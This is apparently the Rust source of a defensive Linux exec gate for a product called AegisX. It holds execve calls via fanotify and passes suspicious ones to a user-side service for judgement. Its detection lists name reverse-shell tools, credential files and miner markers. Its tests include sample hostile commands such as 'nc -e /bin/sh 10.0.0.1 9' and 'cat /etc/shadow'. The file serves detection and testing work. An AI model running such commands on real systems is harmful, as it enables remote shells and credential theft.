//! aegisx-exec-gate: keep a suspicious command from starting until AegisX has an answer.
//!
//! fanotify FAN_OPEN_EXEC_PERM makes the kernel wait inside `execve`, before the new
//! program exists. Ordinary commands are waved through here at once; the few with a
//! suspicious shape are described to the user's AegisX Protect over a socket, which says
//! allow, deny, or hold (while it asks the user). Nothing has run while a command is held,
//! so "block" always works and no terminal sees a stopped job.
//!
//! Safety first, because every program start on the machine passes here:
//!   * no Protect connected for a user = that user's commands pass untouched;
//!   * no answer within ANSWER_TIME = pass (the detection that follows still sees it);
//!   * the process dying in any way closes the fanotify group: the kernel lets all pass;
//!   * a watchdog ends the process when its loop stalls;
//!   * system accounts (uid < 1000) are never held.

use std::collections::{HashMap, VecDeque};
use std::ffi::CString;
use std::fs;
use std::io::{Read, Write};
use std::os::fd::{AsRawFd, FromRawFd, RawFd};
use std::os::unix::fs::{FileExt, MetadataExt, PermissionsExt};
use std::os::unix::net::{UnixListener, UnixStream};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::time::{Duration, Instant};

const ANSWER_TIME: Duration = Duration::from_millis(1000);
const EXTRA_TIME: Duration = Duration::from_secs(5);
const MAX_ARG: usize = 128 * 1024; // the kernel allows no longer argument
const MAX_ARGV: usize = 256 * 1024;
const HOLD_LIMIT: Duration = Duration::from_secs(3600);
const MAX_PENDING: usize = 128;
const STALL_LIMIT_MS: u64 = 3000;
const TEMP: [&str; 3] = ["/tmp/", "/var/tmp/", "/dev/shm/"];

static STOP: AtomicBool = AtomicBool::new(false);
static TICK: AtomicU64 = AtomicU64::new(0);

extern "C" fn on_signal(_: libc::c_int) {
    STOP.store(true, Ordering::SeqCst);
}

// ---------------- what is about to start ----------------

#[derive(Debug, Default, Clone)]
struct Start {
    file: String,
    asked: String,
    argv: Vec<String>,
    env: HashMap<String, String>,
    stdin_pipe: bool,
}

fn base(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

fn in_temp(path: &str) -> bool {
    TEMP.iter().any(|t| path.starts_with(t))
}

/// Could lead into a temp folder once links, `..` and the working folder are followed.
fn may_be_temp(path: &str) -> bool {
    in_temp(&format!("{path}/"))
        || (path.contains('/') && !path.starts_with('/'))
        || path.contains("/../")
        || path.contains("//")
}

/// Variables naming code that a program runs by itself before its real work.
const STARTUP: [&str; 7] = [
    "BASH_ENV", "ENV", "PYTHONSTARTUP", "PERL5OPT", "RUBYOPT", "NODE_OPTIONS", "JAVA_TOOL_OPTIONS",
];
const KEPT_VARIABLES: [&str; 5] = ["PATH", "LD_PRELOAD", "LD_AUDIT", "LD_LIBRARY_PATH", "PYTHONPATH"];

fn is_interpreter(name: &str) -> bool {
    const SHELLS: [&str; 9] = ["sh", "bash", "dash", "zsh", "ksh", "mksh", "ash", "fish", "busybox"];
    const CODE: [&str; 10] =
        ["python", "perl", "ruby", "node", "php", "lua", "awk", "gawk", "mawk", "deno"];
    SHELLS.contains(&name) || CODE.iter().any(|c| name.starts_with(c))
}

/// Cheap first look: could this start matter at all? Deliberately generous; the real
/// judgement is AegisX Protect's. What says "no" here passes in microseconds.
fn worth_a_look(s: &Start) -> bool {
    if in_temp(&s.file) || in_temp(&s.asked) || s.file.starts_with("/memfd:") {
        return true;
    }
    // AppImage and PyInstaller programs point LD_LIBRARY_PATH at their own unpacked copy.
    if ["LD_LIBRARY_PATH", "PYTHONPATH"].iter().any(|k| {
        s.env.get(*k).is_some_and(|v| v.split(':').any(|p| {
            (may_be_temp(p) || p == ".")
                && !p.starts_with("/tmp/.mount_") && !p.starts_with("/tmp/_MEI")
        }))
    }) {
        return true;
    }
    if ["LD_PRELOAD", "LD_AUDIT"].iter().any(|k| {
        s.env.get(*k).is_some_and(|v| v.split([':', ' ']).any(may_be_temp))
    }) {
        return true;
    }
    // BASH_ENV may be a bare name, a link or `$(command)`; only system files are waved through.
    if STARTUP.iter().any(|k| {
        s.env.get(*k).is_some_and(|v| match *k {
            "BASH_ENV" => !v.is_empty() && (v.contains("..") || !(v.starts_with("/usr/") || v.starts_with("/etc/"))),
            _ => TEMP.iter().any(|t| v.contains(t)) || v.contains("./"),
        })
    }) {
        return true;
    }
    let typed = s.argv.first().map(String::as_str).unwrap_or("");
    if typed.starts_with('[') {
        return true;
    }
    let args = &s.argv[s.argv.len().min(1)..];
    const SECRETS: [&str; 13] = [
        "/etc/shadow", "/etc/gshadow", "/.ssh/", "/environ", "Login Data", "logins.json",
        "key4.db", "/.aws/", "/.gnupg", ".netrc", "/.kube/", "stratum+", "_history",
    ];
    if args.iter().any(|a| SECRETS.iter().any(|m| a.contains(m))) {
        return true;
    }
    [base(typed), base(&s.file)].iter().any(|name| match *name {
        "nc" | "ncat" | "netcat" | "telnet" | "shred" | "dd" | "setenforce" | "ufw" | "pkill"
        | "killall" => true,
        // Linkers: not suspicious, but AegisX must know which programs were built here.
        "ld" | "lld" | "mold" | "link" | "tcc" | "ld.bfd" | "ld.lld" | "ld.gold" => true,
        // What may feed `… | sh`; noted now, it can be gone when the shell is looked at.
        "curl" | "wget" | "base64" | "base32" | "xxd" | "rev" | "gunzip" | "zcat" | "gzip"
        | "bunzip2" | "bzcat" | "xzcat" | "unxz" | "xz" | "zstd" | "zstdcat" | "uudecode"
        | "gpg" | "openssl" => true,
        "rm" => args.iter().any(|a| a.starts_with('-') && a.to_lowercase().contains('r')),
        "find" => args.iter().any(|a| a == "-delete" || a.starts_with("-exec")),
        "chmod" => args.iter().any(|a| in_temp(a) || a.contains("+s") || a.starts_with('4')),
        "systemctl" => args.iter().any(|a| a.contains("aegisx") || a.contains("firewall")),
        "docker" | "podman" => args.iter().any(|a| a.contains("privileged") || a.contains(":/")),
        n if n.starts_with("socat") || n.starts_with("nc.") => true,
        n if is_interpreter(n) => {
            const CODE: [&str; 28] = [
                "/dev/tcp", "/dev/udp", "socket", "Socket", "base64", "exec(", "eval", "urlopen",
                "pty", "/inet/", "| sh", "|sh", "| bash", "|bash", "mkfifo", "exec -a",
                "fsockopen", "ztcp", "/etc/shadow", "requests", "http.server", "xmrig", "b64", "nc ", "ncat", "netcat", "socat",
                "telnet",
            ];
            (args.is_empty() && s.stdin_pipe)
                || args.iter().take(4).any(|a| {
                    in_temp(a) || a.starts_with("/dev/fd/") || a.starts_with("/proc/self/fd/")
                })
                || args.iter().any(|a| CODE.iter().any(|c| a.contains(c)))
        }
        _ => false,
    })
}

// ---------------- reading the caller, which is waiting inside execve ----------------

struct Caller {
    memory: fs::File,
    path: u64,
    argv: u64,
    envp: u64,
}

/// Where execve/execveat's arguments are, from /proc/TID/syscall. `None`: not such a call.
fn exec_call(tid: i32) -> Option<Caller> {
    let mut text = String::new();
    for _ in 0..200 {
        text = fs::read_to_string(format!("/proc/{tid}/syscall")).ok()?;
        if !text.starts_with("running") {
            break;
        }
        // The event can reach us a moment before the caller has gone to sleep.
        std::thread::sleep(Duration::from_micros(20));
    }
    let (path, argv, envp) = exec_pointers(&text)?;
    let memory = fs::File::open(format!("/proc/{tid}/mem")).ok()?;
    Some(Caller { memory, path, argv, envp })
}

fn exec_pointers(text: &str) -> Option<(u64, u64, u64)> {
    let words: Vec<&str> = text.split_whitespace().collect();
    let word = |i: usize| {
        words.get(i).and_then(|w| u64::from_str_radix(w.trim_start_matches("0x"), 16).ok())
    };
    match *words.first()? {
        "59" => Some((word(1)?, word(2)?, word(3)?)),
        "322" => Some((word(2)?, word(3)?, word(4)?)),
        _ => None,
    }
}

impl Caller {
    fn text(&self, at: u64, limit: usize) -> Option<String> {
        let mut out: Vec<u8> = Vec::new();
        let mut at = at;
        while out.len() < limit {
            // Never cross a page in one read: the next one may not be mapped.
            let mut chunk = [0u8; 256];
            let room = (4096 - (at % 4096)).min(256) as usize;
            let n = self.memory.read_at(&mut chunk[..room], at).ok().filter(|n| *n > 0)?;
            if let Some(end) = chunk[..n].iter().position(|b| *b == 0) {
                out.extend_from_slice(&chunk[..end]);
                return Some(String::from_utf8_lossy(&out).into_owned());
            }
            out.extend_from_slice(&chunk[..n]);
            at += n as u64;
        }
        Some(String::from_utf8_lossy(&out).into_owned())
    }

    fn pointers(&self, at: u64, limit: usize) -> Vec<u64> {
        let mut out = Vec::new();
        for i in 0..limit as u64 {
            let mut raw = [0u8; 8];
            if at == 0 || self.memory.read_exact_at(&mut raw, at + i * 8).is_err() {
                break;
            }
            match u64::from_ne_bytes(raw) {
                0 => break,
                p => out.push(p),
            }
        }
        out
    }

    fn describe(&self, tid: i32, file: String) -> Start {
        let mut s = Start { file, asked: self.text(self.path, 4096).unwrap_or_default(),
                            ..Default::default() };
        let mut total = 0;
        for p in self.pointers(self.argv, 4096) {
            let arg = self.text(p, MAX_ARG).unwrap_or_default();
            total += arg.len();
            s.argv.push(arg);
            if total > MAX_ARGV {
                break;
            }
        }
        for p in self.pointers(self.envp, 512) {
            let mut head = [0u8; 20];
            let n = self.memory.read_at(&mut head, p).unwrap_or(0);
            if KEPT_VARIABLES.iter().chain(&STARTUP).any(|k| head[..n].strip_prefix(k.as_bytes()).is_some_and(|r| r.first() == Some(&b'=')))
                && let Some(entry) = self.text(p, 4096)
                && let Some((key, value)) = entry.split_once('=')
            {
                s.env.insert(key.to_string(), value.to_string());
            }
        }
        s.stdin_pipe = fs::read_link(format!("/proc/{tid}/fd/0"))
            .is_ok_and(|l| l.to_string_lossy().starts_with("pipe:"));
        if !s.asked.starts_with('/')
            && let Ok(cwd) = fs::read_link(format!("/proc/{tid}/cwd"))
        {
            s.asked = format!("{}/{}", cwd.to_string_lossy(), s.asked.trim_start_matches("./"));
        }
        s
    }
}

fn ids(tid: i32) -> Option<(i32, i32, u32)> {
    let status = fs::read_to_string(format!("/proc/{tid}/status")).ok()?;
    let field = |name: &str| {
        status.lines().find(|l| l.starts_with(name))?.split_whitespace().nth(1)?.parse::<i64>().ok()
    };
    Some((field("Tgid:")? as i32, field("PPid:")? as i32, field("Uid:")? as u32))
}

// ---------------- the service ----------------

struct Client {
    stream: UnixStream,
    pid: i32,
    buffer: Vec<u8>,
}

struct Pending {
    fd: RawFd,
    tid: i32,
    uid: u32,
    until: Instant,
    held: bool,
    extended: bool, // the client asked for more time to judge
    refuse_if_lost: bool,
    key: u64,
}

#[derive(Default)]
struct Counts {
    seen: u64,
    judged: u64,
    held: u64,
    denied: u64,
    timeouts: u64,
    slowest_us: u64,
}

struct Gate {
    group: RawFd,
    listener: UnixListener,
    clients: HashMap<u32, Client>,
    pending: HashMap<u64, Pending>,
    passed: VecDeque<(u64, Instant)>, // the same execve asks again for its interpreter/loader
    next_id: u64,
    counts: Counts,
    state: PathBuf,
}

fn fingerprint(tid: i32, call: &Caller, start: &Start) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    (tid, call.path, call.argv, &start.asked, &start.argv).hash(&mut h);
    h.finish()
}

impl Gate {
    fn answer(&self, fd: RawFd, allow: bool) {
        let response = libc::fanotify_response {
            fd,
            response: if allow { libc::FAN_ALLOW } else { libc::FAN_DENY },
        };
        unsafe {
            libc::write(self.group, &response as *const _ as *const libc::c_void,
                        std::mem::size_of_val(&response));
            libc::close(fd);
        }
    }

    fn settle(&mut self, id: u64, allow: bool) {
        if let Some(p) = self.pending.remove(&id) {
            self.answer(p.fd, allow);
            if allow {
                self.remember(p.key);
            } else {
                self.counts.denied += 1;
            }
        }
    }

    fn remember(&mut self, key: u64) {
        self.passed.push_back((key, Instant::now()));
        while self.passed.len() > 256 {
            self.passed.pop_front();
        }
    }

    fn drop_client(&mut self, uid: u32) {
        self.clients.remove(&uid);
        let lost: Vec<(u64, bool)> = self.pending.iter().filter(|(_, p)| p.uid == uid)
            .map(|(id, p)| (*id, !p.refuse_if_lost)).collect();
        for (id, allow) in lost {
            self.settle(id, allow);
        }
    }

    fn tell(&mut self, uid: u32, message: &serde_json::Value) -> bool {
        let line = format!("{message}\n");
        let ok = self.clients.get_mut(&uid)
            .is_some_and(|c| c.stream.write_all(line.as_bytes()).is_ok());
        if !ok {
            self.drop_client(uid);
        }
        ok
    }

    /// One exec about to happen. Returns true when it may pass right away.
    fn look(&mut self, tid: i32, fd: RawFd) -> bool {
        if self.clients.is_empty() || tid == std::process::id() as i32 {
            return true;
        }
        let Some((pid, ppid, uid)) = ids(tid) else { return true };
        let Some(client) = self.clients.get(&uid) else { return true };
        if pid == client.pid || ppid == client.pid {
            return true; // Protect's own notifications and dialogs
        }
        let Some(call) = exec_call(tid) else { return true };
        let file = fs::read_link(format!("/proc/self/fd/{fd}"))
            .map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        let start = call.describe(tid, file);
        if !worth_a_look(&start) || self.pending.len() >= MAX_PENDING {
            return true;
        }
        let key = fingerprint(tid, &call, &start);
        self.passed.retain(|(_, at)| at.elapsed() < Duration::from_secs(2));
        if self.passed.iter().any(|(k, _)| *k == key) {
            return true;
        }
        self.counts.judged += 1;
        self.next_id += 1;
        let id = self.next_id;
        self.pending.insert(id, Pending {
            fd, tid, uid, key, held: false, refuse_if_lost: false,
            until: Instant::now() + ANSWER_TIME,
            extended: false,
        });
        let mut head = [0u8; 256];
        let n = unsafe { libc::pread(fd, head.as_mut_ptr() as *mut libc::c_void, 256, 0) };
        let shebang = if n > 2 && &head[..2] == b"#!" {
            String::from_utf8_lossy(&head[2..n as usize]).lines().next().unwrap_or("").to_string()
        } else {
            String::new()
        };
        self.tell(uid, &serde_json::json!({
            "id": id, "pid": pid, "ppid": ppid, "uid": uid, "file": start.file,
            "asked": start.asked, "argv": start.argv, "env": start.env,
            "stdin_pipe": start.stdin_pipe, "shebang": shebang,
        }));
        false // answered later (or already, when the client was just lost)
    }

    fn read_events(&mut self) {
        let mut buffer = [0u64; 1024]; // u64: event records need 8-byte alignment
        loop {
            let n = unsafe {
                libc::read(self.group, buffer.as_mut_ptr() as *mut libc::c_void, 8192)
            };
            if n <= 0 {
                return;
            }
            let (mut at, n) = (0usize, n as usize);
            let size = std::mem::size_of::<libc::fanotify_event_metadata>();
            while at + size <= n {
                let meta = unsafe {
                    std::ptr::read_unaligned((buffer.as_ptr() as *const u8).add(at)
                        as *const libc::fanotify_event_metadata)
                };
                if (meta.event_len as usize) < size {
                    break;
                }
                at += meta.event_len as usize;
                if meta.fd < 0 {
                    continue;
                }
                let began = Instant::now();
                self.counts.seen += 1;
                if meta.mask & libc::FAN_OPEN_EXEC_PERM == 0 {
                    unsafe { libc::close(meta.fd) };
                } else if self.look(meta.pid, meta.fd) {
                    self.answer(meta.fd, true);
                }
                self.counts.slowest_us =
                    self.counts.slowest_us.max(began.elapsed().as_micros() as u64);
                TICK.fetch_add(1, Ordering::Relaxed);
            }
        }
    }

    fn accept(&mut self) {
        while let Ok((stream, _)) = self.listener.accept() {
            let mut cred: libc::ucred = unsafe { std::mem::zeroed() };
            let mut len = std::mem::size_of::<libc::ucred>() as libc::socklen_t;
            let ok = unsafe {
                libc::getsockopt(stream.as_raw_fd(), libc::SOL_SOCKET, libc::SO_PEERCRED,
                                 &mut cred as *mut _ as *mut libc::c_void, &mut len)
            } == 0;
            // One Protect per user; a second one cannot push a living one aside.
            if ok && cred.uid >= 1000 && !self.clients.contains_key(&cred.uid) {
                let _ = stream.set_nonblocking(true);
                // A long command line must fit in one write, or the client would be dropped.
                let room: libc::c_int = 4 * 1024 * 1024;
                unsafe {
                    libc::setsockopt(stream.as_raw_fd(), libc::SOL_SOCKET, libc::SO_SNDBUFFORCE,
                                     &room as *const _ as *const libc::c_void,
                                     std::mem::size_of::<libc::c_int>() as libc::socklen_t);
                }
                self.clients.insert(cred.uid, Client { stream, pid: cred.pid, buffer: Vec::new() });
            }
        }
    }

    fn read_client(&mut self, uid: u32) {
        let mut lost = false;
        let mut lines: Vec<Vec<u8>> = Vec::new();
        if let Some(client) = self.clients.get_mut(&uid) {
            let mut chunk = [0u8; 4096];
            loop {
                match client.stream.read(&mut chunk) {
                    Ok(0) => { lost = true; break }
                    Ok(n) => client.buffer.extend_from_slice(&chunk[..n]),
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                    Err(_) => { lost = true; break }
                }
            }
            while let Some(end) = client.buffer.iter().position(|b| *b == b'\n') {
                lines.push(client.buffer.drain(..=end).collect());
            }
            lost |= client.buffer.len() > 65536;
        }
        for line in lines {
            let Ok(reply) = serde_json::from_slice::<serde_json::Value>(&line) else { continue };
            let Some(id) = reply["id"].as_u64() else { continue };
            // A client only ever decides about its own user's commands.
            if self.pending.get(&id).is_none_or(|p| p.uid != uid) {
                continue;
            }
            match reply["do"].as_str() {
                Some("allow") => self.settle(id, true),
                Some("deny") => self.settle(id, false),
                Some("hold") => {
                    if let Some(p) = self.pending.get_mut(&id) {
                        p.held = true;
                        p.refuse_if_lost = reply["refuse_if_lost"].as_bool().unwrap_or(false);
                        p.until = Instant::now() + HOLD_LIMIT;
                        self.counts.held += 1;
                    }
                }
                // Still judging. Granted once: a client that hangs cannot hold anything up.
                Some("wait") => {
                    if let Some(p) = self.pending.get_mut(&id)
                        && !p.held && !p.extended
                    {
                        p.extended = true;
                        p.until = Instant::now() + EXTRA_TIME;
                    }
                }
                _ => {}
            }
        }
        if lost {
            self.drop_client(uid);
        }
    }

    fn expire(&mut self) {
        let now = Instant::now();
        let due: Vec<(u64, bool)> = self.pending.iter().filter(|(_, p)| now >= p.until)
            .map(|(id, p)| (*id, p.held)).collect();
        for (id, held) in due {
            if !held {
                self.counts.timeouts += 1;
            }
            self.settle(id, !held);
        }
        let gone: Vec<(u64, u32)> = self.pending.iter()
            .filter(|(_, p)| p.held && !PathBuf::from(format!("/proc/{}", p.tid)).exists())
            .map(|(id, p)| (*id, p.uid)).collect();
        for (id, uid) in gone {
            self.settle(id, false);
            self.tell(uid, &serde_json::json!({"id": id, "gone": true}));
        }
    }

    fn write_status(&self) {
        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs()).unwrap_or(0);
        let c = &self.counts;
        let status = serde_json::json!({
            "pid": std::process::id(), "heartbeat": now, "clients": self.clients.len(),
            "waiting": self.pending.len(), "seen": c.seen, "judged": c.judged, "held": c.held,
            "denied": c.denied, "timeouts": c.timeouts, "slowest_us": c.slowest_us,
        });
        let tmp = self.state.join("gate.json.tmp");
        if fs::write(&tmp, format!("{status}\n")).is_ok() {
            let _ = fs::set_permissions(&tmp, fs::Permissions::from_mode(0o644));
            let _ = fs::rename(&tmp, self.state.join("gate.json"));
        }
    }

    fn run(&mut self) {
        let mut last_status = Instant::now() - Duration::from_secs(60);
        let mut last_alive = last_status;
        while !STOP.load(Ordering::SeqCst) {
            TICK.fetch_add(1, Ordering::Relaxed);
            let uids: Vec<u32> = self.clients.keys().copied().collect();
            let mut fds = vec![self.group, self.listener.as_raw_fd()];
            fds.extend(uids.iter().map(|u| self.clients[u].stream.as_raw_fd()));
            let mut polled: Vec<libc::pollfd> =
                fds.iter().map(|fd| libc::pollfd { fd: *fd, events: libc::POLLIN, revents: 0 }).collect();
            let wait = if self.pending.is_empty() { 500 } else { 50 };
            unsafe { libc::poll(polled.as_mut_ptr(), polled.len() as libc::nfds_t, wait) };
            if polled[1].revents != 0 {
                self.accept();
            }
            for (i, uid) in uids.iter().enumerate() {
                if polled[i + 2].revents != 0 {
                    self.read_client(*uid);
                }
            }
            if polled[0].revents != 0 {
                self.read_events();
            }
            self.expire();
            if last_alive.elapsed() > Duration::from_secs(1) {
                alive();
                last_alive = Instant::now();
            }
            if last_status.elapsed() > Duration::from_secs(5) {
                self.write_status();
                last_status = Instant::now();
            }
        }
        let all: Vec<(u64, bool)> =
            self.pending.iter().map(|(id, p)| (*id, !p.refuse_if_lost)).collect();
        for (id, allow) in all {
            self.settle(id, allow);
        }
    }
}

/// Tell systemd we are alive (WatchdogSec): it ends us if even our own watchdog is frozen.
fn alive() {
    if let Ok(path) = std::env::var("NOTIFY_SOCKET")
        && let Ok(socket) = std::os::unix::net::UnixDatagram::unbound()
    {
        let _ = socket.send_to(b"READY=1\nWATCHDOG=1", path);
    }
}

fn watchdog() {
    std::thread::spawn(|| {
        let mut last = TICK.load(Ordering::Relaxed);
        let mut stalled = 0;
        loop {
            std::thread::sleep(Duration::from_millis(250));
            let now = TICK.load(Ordering::Relaxed);
            stalled = if now == last { stalled + 250 } else { 0 };
            last = now;
            if stalled >= STALL_LIMIT_MS {
                // Closing the group is what frees every waiting program: leave at once.
                unsafe { libc::_exit(70) };
            }
        }
    });
}

fn open_group() -> Result<RawFd, String> {
    let group = unsafe {
        libc::fanotify_init(
            libc::FAN_CLASS_CONTENT | libc::FAN_CLOEXEC | libc::FAN_NONBLOCK
                | libc::FAN_UNLIMITED_QUEUE | libc::FAN_REPORT_TID,
            (libc::O_RDONLY | libc::O_LARGEFILE | libc::O_CLOEXEC) as libc::c_uint,
        )
    };
    if group < 0 {
        return Err(format!("fanotify_init: {}", std::io::Error::last_os_error()));
    }
    let mut marked = Vec::new();
    for path in ["/", "/usr", "/home", "/tmp", "/var", "/var/tmp", "/opt", "/dev/shm"] {
        let Ok(meta) = fs::metadata(path) else { continue };
        if marked.contains(&meta.dev()) {
            continue;
        }
        let target = CString::new(path).map_err(|e| e.to_string())?;
        let done = unsafe {
            libc::fanotify_mark(group, libc::FAN_MARK_ADD | libc::FAN_MARK_FILESYSTEM,
                                libc::FAN_OPEN_EXEC_PERM, libc::AT_FDCWD, target.as_ptr())
        };
        if done == 0 {
            marked.push(meta.dev());
        } else if path == "/" {
            return Err(format!("fanotify_mark /: {}", std::io::Error::last_os_error()));
        }
    }
    Ok(group)
}

fn run() -> Result<(), String> {
    let mut state = PathBuf::from("/run/aegisx-gate");
    let mut gid = 0u32;
    let args: Vec<String> = std::env::args().skip(1).collect();
    for pair in args.chunks(2) {
        match (pair[0].as_str(), pair.get(1)) {
            ("--state-dir", Some(v)) => state = PathBuf::from(v),
            ("--gid", Some(v)) => gid = v.parse().map_err(|_| "bad --gid")?,
            _ => return Err(format!("unknown argument {}", pair[0])),
        }
    }
    fs::create_dir_all(&state).map_err(|e| format!("state dir: {e}"))?;
    let address = state.join("gate.sock");
    let _ = fs::remove_file(&address);
    let listener = UnixListener::bind(&address).map_err(|e| format!("socket: {e}"))?;
    listener.set_nonblocking(true).map_err(|e| e.to_string())?;
    let c_address = CString::new(address.as_os_str().as_encoded_bytes()).map_err(|e| e.to_string())?;
    unsafe {
        libc::chown(c_address.as_ptr(), 0, gid);
        libc::chmod(c_address.as_ptr(), 0o660);
        libc::mlockall(libc::MCL_CURRENT | libc::MCL_FUTURE);
        libc::setpriority(libc::PRIO_PROCESS, 0, -10);
        let handler = on_signal as extern "C" fn(libc::c_int) as libc::sighandler_t;
        libc::signal(libc::SIGTERM, handler);
        libc::signal(libc::SIGINT, handler);
        libc::signal(libc::SIGPIPE, libc::SIG_IGN);
    }
    watchdog();
    let group = open_group()?;
    let mut gate = Gate {
        group, listener, clients: HashMap::new(), pending: HashMap::new(),
        passed: VecDeque::new(), next_id: 0, counts: Counts::default(), state,
    };
    gate.run();
    drop(unsafe { fs::File::from_raw_fd(group) });
    let _ = fs::remove_file(gate.state.join("gate.json"));
    let _ = fs::remove_file(address);
    Ok(())
}

fn main() {
    if let Err(error) = run() {
        eprintln!("aegisx-exec-gate: {error}");
        std::process::exit(1);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn start(file: &str, argv: &[&str]) -> Start {
        Start { file: file.into(), asked: file.into(),
                argv: argv.iter().map(|a| a.to_string()).collect(), ..Default::default() }
    }

    #[test]
    fn everyday_commands_pass_without_a_question() {
        for (file, argv) in [
            ("/usr/bin/ls", vec!["ls", "-la"]), ("/usr/bin/git", vec!["git", "status"]),
            ("/usr/bin/bash", vec!["sh", "-c", "gcc -O2 -c a.c"]), ("/usr/bin/make", vec!["make"]),
            ("/usr/bin/python3.14", vec!["python3", "manage.py", "runserver"]),
            ("/usr/bin/rm", vec!["rm", "a.o"]), ("/usr/bin/bash", vec!["bash"]),
        ] {
            assert!(!worth_a_look(&start(file, &argv)), "{argv:?}");
        }
    }

    #[test]
    fn suspicious_shapes_are_looked_at() {
        for (file, argv) in [
            ("/usr/bin/ncat", vec!["nc", "-e", "/bin/sh", "10.0.0.1", "9"]),
            ("/usr/bin/ncat", vec!["kworker", "10.0.0.1"]),
            ("/var/tmp/sys_check", vec!["/var/tmp/sys_check"]),
            ("/usr/bin/bash", vec!["bash", "/tmp/.x.sh"]),
            ("/usr/bin/bash", vec!["bash", "-c", "nc -e /bin/sh 10.0.0.1 9; true"]),
            ("/usr/bin/cat", vec!["cat", "/etc/shadow"]),
            ("/usr/bin/sleep", vec!["[kworker/u8:1]", "2"]),
            ("/usr/bin/python3.14", vec!["python3", "-c", "import socket"]),
        ] {
            assert!(worth_a_look(&start(file, &argv)), "{argv:?}");
        }
        let mut piped = start("/usr/bin/bash", &["sh"]);
        let mut library = start("/usr/bin/id", &["id"]);
        library.env.insert("LD_LIBRARY_PATH".into(), "/tmp/fake_lib".into());
        assert!(worth_a_look(&library));
        library.env.insert("LD_LIBRARY_PATH".into(), "/tmp/.mount_App1/usr/lib".into());
        assert!(!worth_a_look(&library));
        for (key, value, looked_at) in [
            ("BASH_ENV", "/tmp/b_env.sh", true),
            ("BASH_ENV", "b_env.sh", true),
            ("BASH_ENV", "/usr/share/lmod/lmod/init/bash", false),
            ("ENV", "production", false),
            ("NODE_OPTIONS", "--require /tmp/x.js", true),
            ("NODE_OPTIONS", "--max-old-space-size=4096", false),
            ("LD_PRELOAD", "./x.so", true),
            ("LD_PRELOAD", "/usr/../tmp/x.so", true),
            ("LD_PRELOAD", "libjemalloc.so.2", false),
        ] {
            let mut hooked = start("/usr/bin/true", &["true"]);
            hooked.env.insert(key.into(), value.into());
            assert_eq!(worth_a_look(&hooked), looked_at, "{key}={value}");
        }
        piped.stdin_pipe = true;
        assert!(worth_a_look(&piped));
        let mut hooked = start("/usr/bin/id", &["id"]);
        hooked.env.insert("LD_PRELOAD".into(), "/tmp/libfake.so".into());
        assert!(worth_a_look(&hooked));
    }

    #[test]
    fn exec_arguments_are_found_for_both_calls() {
        assert_eq!(exec_pointers("59 0x10 0x20 0x30 0x0 0x0 0x0 0x7 0x8"), Some((16, 32, 48)));
        assert_eq!(exec_pointers("322 0x3 0x10 0x20 0x30 0x0 0x0 0x7 0x8"), Some((16, 32, 48)));
        assert_eq!(exec_pointers("0 0x3 0x10"), None);
        assert_eq!(exec_pointers("running"), None);
    }
}
